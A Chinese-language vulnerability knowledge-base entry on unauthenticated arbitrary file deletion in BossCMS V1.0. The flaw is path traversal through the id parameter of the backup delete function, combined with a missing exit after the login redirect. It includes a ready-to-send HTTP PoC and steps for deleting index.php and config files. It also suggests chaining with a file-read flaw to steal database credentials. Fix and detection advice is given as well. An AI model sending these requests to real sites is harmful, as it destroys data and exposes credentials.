---
id: web-generic-file-inclusion-bosscms-backup-delete-id-traversal-unlink
title: BossCMS 后台备份删除 func=delete 的 id 直拼 backup/sql/：../ 穿越 dir::delete 任意文件删除（未授权可调用）
type: scenario
domain: web
path: web/generic/file-inclusion
technique: bosscms-backup-delete-id-path-traversal-unlink
aliases:
- BossCMS 任意文件删除
- BossCMS 备份删除穿越
- backup func=delete id 路径穿越
- dir::delete unlink 穿越
- BossCMS 未授权删文件
tags:
- web
- php
- bosscms
- cms
- file-delete
- arbitrary-file-deletion
- path-traversal
- code-audit
- missing-exit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: BossCMS V1.0（程序版本 V1.0.0，原文标注）
verification:
  verified_by: verifier-V847
  verified_at: '2026-11-16T06:45:49+08:00'
  notes: 已对照原文与 47 张截图核对：delete() 要求 POST url+GET id，id 逗号分割后拼 SYSTEM_PATH.backup/sql/ 再 dir::delete(unlink)，无 ../ 过滤；authenticated 删除 test.txt 成功属实；admin::init 未登录 header 不 exit 属实。已更正：str_replace 的 P 为常量占位符 'BOSSCMS@DELOT_T'（非字母 P），并修正未授权截图为「没有删除对象！」（因文件已被先前步骤删除，delete() 仍在 302 前执行）的表述。affected_versions「BossCMS V1.0（程序版本 V1.0.0，原文标注）」与标题/后台首页一致。未验证点：未本地复跑。
---

## 一句话结论

BossCMS 后台“数据备份”列表的删除功能 `func=delete` 把 GET 参数 `id` 直接拼到 `SYSTEM_PATH.$this->sql`（`system/backup/sql/`）后交给 `dir::delete()`，未过滤 `../`；提交 `id=../../../test.txt` 且同时带上 `POST url` 参数，即可删除站点根目录下的任意文件，配合 `admin::init()` 未登录只 `header()` 跳转不退出，未授权也能执行。

## 原理

- **入口与参数**：路由 `POST /admin/?mold=safe&part=backup&func=delete&id=<文件名>` 经 `into::load_class()` 加载 `system/admin/safe/backup.class.php` 并调用 `delete()`；函数要求 `isset($_POST['url']) && isset($_GET['id'])` 同时成立才进入逻辑。
- **拼接与校验缺位**：`$arr = explode(',', $_GET['id'])` 后逐个 `$file = SYSTEM_PATH.$this->sql.str_replace(P,'',$id)`（P 为 enter.php 中定义的常量占位符 `'BOSSCMS@DELOT_T'`），本类 `$sql='backup/sql/'`；代码只做 `is_file($file)` 存在性判断，没有 `..` 段折叠、basename 或目录 containment 校验，`../` 直接把路径带出备份目录。
- **删除方式**：命中的文件进入 `$del` 数组，随后 `dir::delete($file)`：`replace()` 统一分隔符后 `is_file` 为真即 `unlink()`，否则递归删除目录；`unlink` 对穿越后的真实路径同样生效，且 `id` 可用逗号批量传多个文件。
- **为什么未授权可用**：backup 类继承 admin，`admin::init()` 读不到 `manager` 会话时只 `header('Location: ...login')`，没有 `exit/die`，PHP 继续执行到 `delete()`；未登录请求同样会先跑完删除逻辑再随 302 返回结果（原文未登录截图因目标文件已被前一步删除而显示「没有删除对象！」，但 delete() 已执行，响应体在跳转前返回；代码路径与登录态无关，文件存在时即删除成功）。
- **与下载同源**：同文件的 `download()` 用同一 `$sql` 基路径 + `$_GET['id']` 做 `readfile`，本篇对应的下载场景已由 [[web-generic-file-inclusion-bosscms-backup-download-id-traversal-readfile]] 覆盖；删除是同一参数模型落到 `unlink` 的写操作版本。

## 触发条件

- 目标为 BossCMS V1.0（`system/admin/safe/backup.class.php` 的 `delete()` 使用 `SYSTEM_PATH.$this->sql.$_GET['id']`）。
- 请求同时带 `POST url` 与 `GET id`（原文规则：post 传 url，get 传 id）。
- 目标文件对 PHP 进程可写/可删；Web 服务用户权限决定可删范围。
- 未授权利用要求 `admin::init()` 的 header 跳转分支无 `exit/die`（该版本满足）。

## 利用步骤

1. 在站点根目录新建 `test.txt` 作为验证目标。
2. 不登录后台（或使用任意会话）构造请求：`POST /admin/?mold=safe&part=backup&func=delete&id=../../../test.txt`，multipart 体带 `url=1`（或任意值）。
3. 发送后收到 302 跳登录页；Burp 中可见跳转前 `delete()` 生成的结果（目标存在时为 `删除成功`，不存在时为 `没有删除对象！`），检查目标文件确认是否消失。
4. 按需把 `id` 换成其他相对路径（`../../../index.php`、配置、上传目录文件），或用逗号分隔批量删除多个文件；增加 `../` 层数可删到站点根之外。
5. 结合同源下载先读取 `system/basic/ini/mysql.ini.php` 获取数据库凭据，再删除或替换关键文件扩大影响。

## PoC

```http
POST /admin/?mold=safe&part=backup&func=delete&id=../../../test.txt HTTP/1.1
Host: bosscms
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryYe2EcUgaamtd4Xnh

------WebKitFormBoundaryYe2EcUgaamtd4Xnh
Content-Disposition: form-data; name="url"

1
------WebKitFormBoundaryYe2EcUgaamtd4Xnh--
```

响应（未登录时仍先执行 delete() 再返回 302 跳登录页，删除结果以响应体 alert 为准）：

```text
HTTP/1.1 302 Found
Location: ?mold=login&part=login&func=init&id=../../../test.txt
```

## 变体与关联

- 批量变体：`id=a.txt,b.txt` 逗号分隔多个文件名，逐个 `is_file` 后统一 `dir::delete`。
- 未授权变体：去掉后台 Cookie 直接请求；`admin::init()` 只跳转不退出，见 [[web-generic-auth-bosscms-admin-init-header-no-exit]]。
- 关联：[[web-generic-file-inclusion-bosscms-backup-download-id-traversal-readfile]]（同文件 download 的任意文件读取）、[[web-generic-file-inclusion-bosscms-ueditor-delete-path-traversal-unlink]]（另一入口 ueditor action=delete 的 `dir::delete` 穿越）、[[web-generic-file-upload-bosscms-ueditor-upload-extension-code-php]]（同 CMS 的任意文件上传）。
- 边界：`str_replace(P,'',$id)` 中的 P 是常量占位符 `'BOSSCMS@DELOT_T'`（enter.php 定义），普通文件名不含该串、不受影响；若路径中恰好包含该占位符会被删去。

## 检测与防御

- 代码修复：删除前对 `$id` 做 basename 或 realpath containment 校验，拒绝含 `..`、绝对路径的输入；备份文件名使用服务器生成的白名单列表。
- 鉴权修复：未登录/无权限分支 `header('Location: ...'); exit;`，业务方法执行前统一拦截。
- 监控：审计“带 `func=delete` 且 id 含 `../`”的请求；关注备份模块返回 302 但后台文件发生变化的异常；Web 目录只读化并保留文件完整性基线。
